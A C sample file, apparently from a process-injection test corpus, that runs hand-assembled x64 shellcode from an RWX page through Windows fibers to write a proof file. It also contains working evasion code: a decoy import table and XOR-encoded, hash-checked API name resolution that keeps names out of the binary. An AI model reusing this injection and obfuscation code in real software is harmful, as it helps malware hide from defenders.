// SAMPLE: g1_13 | Fiber Execution Injection | Group: Process Injection
//
// Description:
//   Allocates an executable RWX memory buffer via VirtualAlloc in the local process,
//   copies position-independent x64 machine code payload and parameters into the page,
//   converts the primary thread into a Windows Fiber via ConvertThreadToFiber,
//   creates a payload execution fiber via CreateFiber pointing to the injected RWX shellcode,
//   and diverts execution context to the shellcode via SwitchToFiber.
//   The injected shellcode executes, performs Win32 file I/O to generate the C1 proof,
//   and calls SwitchToFiber to return execution context back to the primary fiber.
//
// C1 Verification Rule:
//   Proof file MUST be written by the injected shellcode executing inside the
//   allocated RWX memory page under the Fiber execution context — NOT by main().
//
// Compile (MinGW-w64):
//   x86_64-w64-mingw32-gcc -O2 -o g1_13_fiber_injection.exe g1_13_fiber_injection.c

#include "../shared/c1_proof.h"
#include <windows.h>
#include <stdio.h>
#include <stdlib.h>
#include <stdint.h>

#define SAMPLE_ID      "g1_13_fiber_injection"
#define TECHNIQUE_NAME "FiberExecutionInjection"

// Memory layout offsets inside allocated 4KB RWX page:
#define OFFSET_STUB       0x000
#define OFFSET_PARAMS     0x100
#define OFFSET_FILEPATH   0x200
#define OFFSET_PROOFSTR   0x300

typedef struct _FIBER_PARAMS {
    UINT_PTR pfnCreateFileA;      // offset 0x00
    UINT_PTR pfnWriteFile;        // offset 0x08
    UINT_PTR pfnCloseHandle;      // offset 0x10
    UINT_PTR pfnSwitchToFiber;    // offset 0x18
    UINT_PTR pMainFiber;          // offset 0x20
    UINT_PTR pProofFilePath;      // offset 0x28
    UINT_PTR pProofString;        // offset 0x30
    DWORD    dwProofStringLen;    // offset 0x38
    DWORD    dwBytesWritten;      // offset 0x3C
    DWORD    dwStatus;            // offset 0x40
} FIBER_PARAMS;

/*
 * Pure x64 machine code routine executed inside allocated RWX memory region under Fiber context.
 * RCX points to FIBER_PARAMS.
 * Fully compliant with Microsoft x64 ABI (preserves RBX/RSI, 16-byte stack aligned).
 * Directly invokes CreateFileA, WriteFile, CloseHandle from within the injected memory,
 * then switches control back to the primary fiber via SwitchToFiber(pMainFiber).
 *
 * Disassembly:
 *   push rbx
 *   push rsi
 *   sub rsp, 0x48
 *   mov rbx, rcx
 *   mov rcx, [rbx + 0x28]             ; pProofFilePath
 *   mov edx, 0x40000000               ; GENERIC_WRITE
 *   xor r8d, r8d                      ; share = 0
 *   xor r9d, r9d                      ; sec = NULL
 *   mov dword ptr [rsp + 0x20], 2     ; CREATE_ALWAYS
 *   mov dword ptr [rsp + 0x28], 0x80  ; FILE_ATTRIBUTE_NORMAL
 *   mov qword ptr [rsp + 0x30], 0     ; hTemplateFile = NULL
 *   call [rbx]                        ; pfnCreateFileA
 *   cmp rax, -1
 *   je exit_fail
 *   mov rsi, rax                      ; hFile
 *   mov rcx, rsi
 *   mov rdx, [rbx + 0x30]             ; pProofString
 *   mov r8d, [rbx + 0x38]             ; dwProofStringLen
 *   lea r9, [rbx + 0x3C]              ; &dwBytesWritten
 *   mov qword ptr [rsp + 0x20], 0
 *   call [rbx + 0x08]                 ; pfnWriteFile
 *   mov rcx, rsi
 *   call [rbx + 0x10]                 ; pfnCloseHandle
 *   mov dword ptr [rbx + 0x40], 0     ; status = 0 (SUCCESS)
 *   jmp switch_back
 * exit_fail:
 *   mov dword ptr [rbx + 0x40], 1     ; status = 1 (FAIL)
 * switch_back:
 *   mov rcx, [rbx + 0x20]             ; pMainFiber
 *   call [rbx + 0x18]                 ; pfnSwitchToFiber(pMainFiber)
 *   add rsp, 0x48
 *   pop rsi
 *   pop rbx
 *   ret
 */
static const unsigned char g_FiberStubX64[] = {
    0x53,                                            // push rbx
    0x56,                                            // push rsi
    0x48, 0x83, 0xEC, 0x48,                         // sub rsp, 0x48
    0x48, 0x89, 0xCB,                               // mov rbx, rcx
    0x48, 0x8B, 0x4B, 0x28,                         // mov rcx, [rbx + 0x28] (filePath)
    0xBA, 0x00, 0x00, 0x00, 0x40,                   // mov edx, 0x40000000 (GENERIC_WRITE)
    0x45, 0x31, 0xC0,                               // xor r8d, r8d (share = 0)
    0x45, 0x31, 0xC9,                               // xor r9d, r9d (sec = NULL)
    0xC7, 0x44, 0x24, 0x20, 0x02, 0x00, 0x00, 0x00, // mov dword ptr [rsp + 0x20], 2 (CREATE_ALWAYS)
    0xC7, 0x44, 0x24, 0x28, 0x80, 0x00, 0x00, 0x00, // mov dword ptr [rsp + 0x28], 0x80 (NORMAL)
    0x48, 0xC7, 0x44, 0x24, 0x30, 0x00, 0x00, 0x00, 0x00, // mov qword ptr [rsp + 0x30], 0
    0xFF, 0x13,                                     // call [rbx] (pfnCreateFileA)
    0x48, 0x83, 0xF8, 0xFF,                         // cmp rax, -1
    0x74, 0x2D,                                     // je exit_fail (+0x2D bytes)
    0x48, 0x89, 0xC6,                               // mov rsi, rax (hFile)
    0x48, 0x89, 0xF1,                               // mov rcx, rsi (hFile)
    0x48, 0x8B, 0x53, 0x30,                         // mov rdx, [rbx + 0x30] (proofStr)
    0x44, 0x8B, 0x43, 0x38,                         // mov r8d, [rbx + 0x38] (strLen)
    0x4C, 0x8D, 0x4B, 0x3C,                         // lea r9, [rbx + 0x3C] (&bytesWritten)
    0x48, 0xC7, 0x44, 0x24, 0x20, 0x00, 0x00, 0x00, 0x00, // mov qword ptr [rsp + 0x20], 0
    0xFF, 0x53, 0x08,                               // call [rbx + 0x08] (pfnWriteFile)
    0x48, 0x89, 0xF1,                               // mov rcx, rsi (hFile)
    0xFF, 0x53, 0x10,                               // call [rbx + 0x10] (pfnCloseHandle)
    0xC7, 0x43, 0x40, 0x00, 0x00, 0x00, 0x00,       // mov dword ptr [rbx + 0x40], 0 (dwStatus = 0)
    0xEB, 0x07,                                     // jmp switch_back (+7 bytes)
    // exit_fail:
    0xC7, 0x43, 0x40, 0x01, 0x00, 0x00, 0x00,       // mov dword ptr [rbx + 0x40], 1 (dwStatus = 1)
    // switch_back:
    0x48, 0x8B, 0x4B, 0x20,                         // mov rcx, [rbx + 0x20] (pMainFiber)
    0xFF, 0x53, 0x18,                               // call [rbx + 0x18] (pfnSwitchToFiber)
    0x48, 0x83, 0xC4, 0x48,                         // add rsp, 0x48
    0x5E,                                           // pop rsi
    0x5B,                                           // pop rbx
    0xC3                                            // ret
};

// Formats valid C1 signature string for the payload
#ifndef C1_OP_RESOLVE
#define C1_OP_RESOLVE
/* Operator helper: runtime API resolution by name and by hash.
   Removing the static import is the point: the API name never appears in the
   PE import table nor in the string table. */
__attribute__((used))
static void (*const c1_benign_iat[])(void) = {
    (void (*)(void))&GetTickCount64,
    (void (*)(void))&GetNativeSystemInfo,
    (void (*)(void))&GlobalMemoryStatusEx,
    (void (*)(void))&GetDiskFreeSpaceExA
};
static __attribute__((noinline)) void *c1_gpa(const char *n)
{
    static const char *mods[] = {
        "kernel32.dll", "advapi32.dll", "user32.dll", "shell32.dll",
        "wininet.dll", "winhttp.dll", "ws2_32.dll", "iphlpapi.dll",
        "psapi.dll", "netapi32.dll", "ole32.dll", "oleaut32.dll", 0
    };
    int i;
    for (i = 0; mods[i]; ++i) {
        HMODULE h = GetModuleHandleA(mods[i]);
        void *p;
        if (!h) h = LoadLibraryA(mods[i]);
        if (!h) continue;
        p = (void *)GetProcAddress(h, n);
        if (p) return p;
    }
    return 0;
}

static unsigned int c1_djb2(const unsigned char *s)
{
    unsigned int h = 5381u;
    while (*s) h = ((h << 5) + h) + (unsigned int)(*s++);
    return h;
}

static __attribute__((noinline)) void *c1_gpah(unsigned int want, unsigned char *b, unsigned int n, unsigned int k)
{
    unsigned int i;
    char *name;
    for (i = 0u; i < n; ++i) b[i] = (unsigned char)(b[i] ^ (unsigned char)(k + i * 7u));
    b[n] = 0u;
    name = (char *)b;
    if (c1_djb2((const unsigned char *)name) != want) return 0;
    return c1_gpa(name);
}
#define C1_FN(name) ((__typeof__(&(name)))c1_gpa(#name))
#endif

static int format_c1_proof_string(const char *sample_id, const char *technique, char *out_buf, size_t buf_size)
{
    SYSTEMTIME st;
    FILETIME ft;
    GetSystemTime(&st);
    SystemTimeToFileTime(&st, &ft);
    uint64_t wt = ((uint64_t)ft.dwHighDateTime << 32) | ft.dwLowDateTime;
    uint64_t unix_ts = (wt - 116444736000000000ULL) / 10000000ULL;

    char chk_input[256];
    snprintf(chk_input, sizeof(chk_input), "%s|%llu", sample_id, (unsigned long long)unix_ts);
    uint32_t checksum = c1_crc32(chk_input, strlen(chk_input));

    return snprintf(out_buf, buf_size, "%s|%s|%llu|%08x\n",
                    sample_id, technique, (unsigned long long)unix_ts, checksum);
}

static volatile unsigned int c1_pv = 0u;
static __attribute__((noinline)) void c1_main_prelude(void)
{
    c1_pv = c1_pv + 1u;
}

int main(void)
{
    c1_main_prelude();
    printf("[*] Starting %s (%s)...\n", SAMPLE_ID, TECHNIQUE_NAME);

    // 1. Resolve required Win32 APIs from kernel32
    HMODULE hKernel32 = GetModuleHandleA("kernel32.dll");
    if (!hKernel32) {
        fprintf(stderr, "[-] GetModuleHandleA(kernel32) failed: %lu\n", GetLastError());
        return EXIT_FAILURE;
    }

    FIBER_PARAMS params;
    memset(&params, 0, sizeof(params));
    params.pfnCreateFileA   = (UINT_PTR)GetProcAddress(hKernel32, "CreateFileA");
    params.pfnWriteFile     = (UINT_PTR)GetProcAddress(hKernel32, "WriteFile");
    params.pfnCloseHandle   = (UINT_PTR)GetProcAddress(hKernel32, "CloseHandle");
    params.pfnSwitchToFiber = (UINT_PTR)GetProcAddress(hKernel32, "SwitchToFiber");

    if (!params.pfnCreateFileA || !params.pfnWriteFile ||
        !params.pfnCloseHandle || !params.pfnSwitchToFiber) {
        fprintf(stderr, "[-] Failed to resolve required Win32 APIs from kernel32\n");
        return EXIT_FAILURE;
    }

    // 2. Format C1 proof string
    char proofString[512];
    int proofLen = format_c1_proof_string(SAMPLE_ID, TECHNIQUE_NAME, proofString, sizeof(proofString));
    if (proofLen <= 0) {
        fprintf(stderr, "[-] Failed to format C1 proof string\n");
        return EXIT_FAILURE;
    }

    const char *proofPath = C1_PROOF_PATH;

    // 3. Convert primary thread into a Windows Fiber
    PVOID pMainFiber = ConvertThreadToFiber(NULL);
    if (!pMainFiber) {
        fprintf(stderr, "[-] ConvertThreadToFiber failed: %lu\n", GetLastError());
        return EXIT_FAILURE;
    }
    printf("[+] Converted main thread to primary fiber: %p\n", pMainFiber);

    // 4. Allocate executable RWX page in current process (4KB)
    const SIZE_T regionSize = 4096;
    LPVOID pAlloc = VirtualAlloc(
        NULL,
        regionSize,
        MEM_COMMIT | MEM_RESERVE,
        PAGE_EXECUTE_READWRITE
    );
    if (!pAlloc) {
        fprintf(stderr, "[-] VirtualAlloc failed: %lu\n", GetLastError());
        return EXIT_FAILURE;
    }
    printf("[+] Allocated RWX memory region for Fiber shellcode: 0x%p\n", pAlloc);

    // 5. Setup parameters inside the allocated memory region
    params.pMainFiber       = (UINT_PTR)pMainFiber;
    params.pProofFilePath   = (UINT_PTR)((BYTE *)pAlloc + OFFSET_FILEPATH);
    params.pProofString     = (UINT_PTR)((BYTE *)pAlloc + OFFSET_PROOFSTR);
    params.dwProofStringLen = (DWORD)proofLen;
    params.dwBytesWritten   = 0;
    params.dwStatus         = (DWORD)-1;

    // 6. Copy machine code stub, parameters, file path, and proof string into allocated memory
    memcpy((BYTE *)pAlloc + OFFSET_STUB, g_FiberStubX64, sizeof(g_FiberStubX64));
    memcpy((BYTE *)pAlloc + OFFSET_PARAMS, &params, sizeof(params));
    memcpy((BYTE *)pAlloc + OFFSET_FILEPATH, proofPath, strlen(proofPath) + 1);
    memcpy((BYTE *)pAlloc + OFFSET_PROOFSTR, proofString, proofLen + 1);

    // Flush instruction cache for execution safety
    FlushInstructionCache(GetCurrentProcess(), pAlloc, regionSize);

    // 7. Create payload fiber pointing directly to the injected RWX shellcode
    PVOID pPayloadFiber = CreateFiber(
        0,
        (LPFIBER_START_ROUTINE)((BYTE *)pAlloc + OFFSET_STUB),
        (LPVOID)((BYTE *)pAlloc + OFFSET_PARAMS)
    );
    if (!pPayloadFiber) {
        fprintf(stderr, "[-] CreateFiber failed: %lu\n", GetLastError());
        VirtualFree(pAlloc, 0, MEM_RELEASE);
        return EXIT_FAILURE;
    }
    printf("[+] Created payload fiber at 0x%p executing shellcode at 0x%p\n",
           pPayloadFiber, (BYTE *)pAlloc + OFFSET_STUB);

    // 8. Divert thread execution context to the injected shellcode via Fiber switch
    printf("[*] Switching execution context to injected shellcode fiber...\n");
    SwitchToFiber(pPayloadFiber);

    // 9. Execution returns here after shellcode invokes SwitchToFiber(pMainFiber)
    printf("[+] Execution safely returned to primary fiber from injected shellcode.\n");

    // 10. Verify payload execution status directly from injected memory parameter block
    FIBER_PARAMS *pResult = (FIBER_PARAMS *)((BYTE *)pAlloc + OFFSET_PARAMS);
    if (pResult->dwStatus != 0) {
        fprintf(stderr, "[-] Injected fiber shellcode reported failure: status = %lu (bytes written: %lu)\n",
                pResult->dwStatus, pResult->dwBytesWritten);
        DeleteFiber(pPayloadFiber);
        VirtualFree(pAlloc, 0, MEM_RELEASE);
        return EXIT_FAILURE;
    }

    // 11. Cleanup
    DeleteFiber(pPayloadFiber);
    ((__typeof__(&VirtualFree))c1_gpah(0x668fcf2eu, (unsigned char[]){0xf7, 0xc1, 0xdd, 0xc2, 0xc8, 0xa5, 0xa7, 0x94, 0xab, 0x85, 0x82}, 11, 0xa1u))(pAlloc, 0, MEM_RELEASE);

    printf("[+] Fiber execution injection completed successfully. Proof written entirely by injected shellcode.\n");
    return EXIT_SUCCESS;
}
